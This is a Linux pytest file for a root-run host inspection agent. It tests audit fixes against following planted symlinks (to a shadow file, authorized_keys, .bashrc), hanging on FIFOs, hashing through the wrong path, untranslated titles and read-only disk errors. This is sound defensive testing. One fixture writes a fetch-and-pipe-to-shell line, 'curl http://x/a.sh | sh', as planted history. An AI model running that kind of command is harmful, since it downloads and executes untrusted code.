# -*- coding: utf-8 -*-
# ==============================================================================
# FILE: tests/test_agente_leitura_de_arquivos.py
# DESCRIPTION: Agent fixes of the 2026-12-12 audit on how the agent (root) reads
#              files a local user controls, and on its local database:
#                REV-009  acquisition followed a link planted after the process
#                         started and copied /etc/shadow into the capture
#                REV-016  the persistence collector read ~/.bashrc and
#                         authorized_keys following links and opening FIFOs
#                REV-020  the executable hash was read through the path, not
#                         through /proc/PID/exe
#                REV-043  persistence titles were stored in English and did not
#                         follow the panel language
#                REV-046  a read-only disk gave "locking protocol" with no cause,
#                         and the agent restarted every 19 s
#              Linux only (symbolic links, FIFOs, /proc).
#
# AUTHOR: Mario Luz (Sys-Inspector Project)
# ==============================================================================

import hashlib
import io
import os
import sys

import pytest

pytestmark = pytest.mark.skipif(not sys.platform.startswith("linux"), reason="Linux only")

RAIZ = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))


def _fonte(*partes):
    with io.open(os.path.join(RAIZ, *partes), encoding="utf-8") as fh:
        return fh.read()


def _acquirer(tmp_path):
    from src.core.acquisition import Acquirer
    return Acquirer({"forensics": {"acquisition": {"enabled": True,
                                                   "dir": str(tmp_path / "acq")}}})


def _segredo(tmp_path):
    alvo = tmp_path / "shadow"
    alvo.write_bytes(b"root:$6$secret:19000::::::\n")
    return str(alvo)


# ------------------------------------------------------------------------------
# REV-009: acquisition
# ------------------------------------------------------------------------------
def test_planted_link_is_not_followed(tmp_path):
    from src.core.acquisition import LINK_SIMBOLICO
    link = str(tmp_path / "x")
    os.symlink(_segredo(tmp_path), link)
    r = _acquirer(tmp_path).acquire_file(link)
    assert r["acquired"] is False and r["reason"] == LINK_SIMBOLICO
    assert "excerpt_b64" not in r
    assert not os.path.isdir(str(tmp_path / "acq")) or os.listdir(str(tmp_path / "acq")) == []


def test_different_inode_at_the_path_is_refused(tmp_path):
    from src.core.acquisition import OBJETO_TROCADO
    alvo = _segredo(tmp_path)
    r = _acquirer(tmp_path).acquire_file(alvo, inode=os.stat(alvo).st_ino + 1)
    assert r["acquired"] is False and r["reason"] == OBJETO_TROCADO


def test_regular_file_is_still_acquired(tmp_path):
    alvo = str(tmp_path / "amostra.bin")
    with io.open(alvo, "wb") as fh:
        fh.write(b"ELF" + b"x" * 100)
    r = _acquirer(tmp_path).acquire_file(alvo, inode=os.stat(alvo).st_ino)
    assert r["acquired"] is True
    assert r["sha256"] == hashlib.sha256(b"ELF" + b"x" * 100).hexdigest()


def test_proc_link_reaches_the_mapped_object_and_records_the_name(tmp_path):
    alvo = str(tmp_path / "lib.so")
    with io.open(alvo, "wb") as fh:
        fh.write(b"mapped")
    with io.open(alvo, "rb") as aberto:
        via_proc = "/proc/self/fd/%d" % aberto.fileno()
        r = _acquirer(tmp_path).acquire_file("/tmp/name-on-disk.so", abrir=via_proc)
    assert r["acquired"] is True and r["path"] == "/tmp/name-on-disk.so"
    assert r["sha256"] == hashlib.sha256(b"mapped").hexdigest()


def test_fifo_still_refused(tmp_path):
    from src.core.acquisition import NAO_E_ARQUIVO_COMUM
    fifo = str(tmp_path / "fifo")
    os.mkfifo(fifo)
    assert _acquirer(tmp_path).acquire_file(fifo)["reason"] == NAO_E_ARQUIVO_COMUM


def test_memory_collector_passes_the_mapped_object():
    fonte = _fonte("src", "collectors", "memory_forensics.py")
    assert '"map_file": "%s/%d/map_files/%s-%s"' in fonte
    assert 'abrir=arriscadas[0].get("map_file")' in fonte
    assert 'inode=lastro.get("disk_inode")' in fonte


# ------------------------------------------------------------------------------
# REV-016: persistence collector
# ------------------------------------------------------------------------------
def _home(tmp_path, monkeypatch):
    from src.collectors import persistence as P
    home = tmp_path / "home" / "eve"
    (home / ".ssh").mkdir(parents=True)
    monkeypatch.setattr(P, "_iter_user_homes", lambda: [("eve", str(home), "/bin/bash")])
    monkeypatch.setattr(P, "ARQUIVOS_SHELL_SISTEMA", ())
    monkeypatch.setattr(P, "_is_recent", lambda m: False)
    return P, home


def test_bashrc_link_is_reported_and_not_read(tmp_path, monkeypatch):
    P, home = _home(tmp_path, monkeypatch)
    historico = tmp_path / "root_history"
    historico.write_text(u"curl http://x/a.sh | sh /tmp/a.sh\n")
    os.symlink(str(historico), str(home / ".bashrc"))
    achados = P._collect_user_shell_init()
    textos = " ".join(repr(a.evidence) for a in achados)
    assert "curl http://x/a.sh" not in textos
    assert any("link simbolico" in a.title for a in achados)


def test_fifo_in_place_of_profile_does_not_hang(tmp_path, monkeypatch):
    P, home = _home(tmp_path, monkeypatch)
    os.mkfifo(str(home / ".profile"))
    P._collect_user_shell_init()


def test_authorized_keys_link_is_reported_and_not_read(tmp_path, monkeypatch):
    P, home = _home(tmp_path, monkeypatch)
    outro = tmp_path / "other"
    outro.write_text(u"ssh-ed25519 AAAA secret-comment\n")
    os.symlink(str(outro), str(home / ".ssh" / "authorized_keys"))
    achados = P._collect_authorized_keys()
    assert "secret-comment" not in " ".join(repr(a.evidence) for a in achados)
    assert [a.technique for a in achados] == ["T1098.004"]


def test_regular_authorized_keys_still_read(tmp_path, monkeypatch):
    P, home = _home(tmp_path, monkeypatch)
    (home / ".ssh" / "authorized_keys").write_text(u"ssh-ed25519 AAAA ops@lab\n")
    achados = P._collect_authorized_keys()
    assert achados and achados[0].evidence["key_comments"] == ["ops@lab"]


# ------------------------------------------------------------------------------
# REV-020: executable hash
# ------------------------------------------------------------------------------
def test_hash_and_size_come_from_one_descriptor(tmp_path):
    from src.collectors.md5_do_executavel import MD5DosExecutaveis
    alvo = tmp_path / "bin"
    alvo.write_bytes(b"abc")
    md5, st, motivo = MD5DosExecutaveis().calcular(str(alvo))
    assert motivo == {} and md5 == hashlib.md5(b"abc").hexdigest() and st.st_size == 3


def test_fifo_does_not_hang_the_hash(tmp_path):
    from src.collectors.md5_do_executavel import MD5DosExecutaveis
    fifo = str(tmp_path / "fifo")
    os.mkfifo(fifo)
    assert MD5DosExecutaveis().calcular(fifo) == (None, None, {})


def test_running_process_hash_is_the_running_image():
    from src.collectors.process_tree import ProcessNode
    no = ProcessNode(os.getpid(), os.getppid(), "python3", os.getuid(), 20)
    no.update_static_info()
    with io.open("/proc/self/exe", "rb") as fh:
        assert no.md5 == hashlib.md5(fh.read()).hexdigest()


# ------------------------------------------------------------------------------
# REV-043: titles in the base language, English in the catalogue
# ------------------------------------------------------------------------------
@pytest.mark.parametrize("titulo,ingles", [
    ("Arquivos de inicializacao do shell inventariados", "Shell startup files inventoried"),
    ("Configuracao do PAM modificada recentemente", "PAM configuration recently modified"),
    ("Arquivo de inicializacao do shell de testmec3 modificado recentemente",
     "Shell startup file of testmec3 recently modified"),
])
def test_persistence_titles_follow_the_language(titulo, ingles):
    from src.core import i18n
    assert i18n.traduzir_frase(titulo, i18n.EN) == ingles
    assert i18n.traduzir_frase(titulo, i18n.PT) != ingles


def test_no_english_title_left_in_the_collector():
    import re
    titulos = re.findall(r'title\s*=\s*\(*"([^"]+)"', _fonte("src", "collectors", "persistence.py"))
    assert titulos
    from src.core import i18n
    assert [t for t in titulos if t not in i18n.INGLES] == []


# ------------------------------------------------------------------------------
# REV-046: local database on a read-only disk
# ------------------------------------------------------------------------------
def test_writable_folder_has_no_cause(tmp_path):
    from src.core.database import causa_de_pasta_sem_escrita
    assert causa_de_pasta_sem_escrita(str(tmp_path)) is None


def test_unwritable_folder_gives_the_cause(tmp_path, monkeypatch):
    import errno
    import tempfile
    from src.core.database import causa_de_pasta_sem_escrita

    def _ro(*a, **k):
        raise OSError(errno.EROFS, "Read-only file system")
    monkeypatch.setattr(tempfile, "mkstemp", _ro)
    assert causa_de_pasta_sem_escrita(str(tmp_path)) == "read-only file system"


def test_agent_waits_before_exiting_only_under_systemd():
    fonte = _fonte("main.py")
    assert "ESPERA_APOS_FALHA_DO_BANCO = 60" in fonte
    assert "os.environ.get(\"INVOCATION_ID\")" in fonte
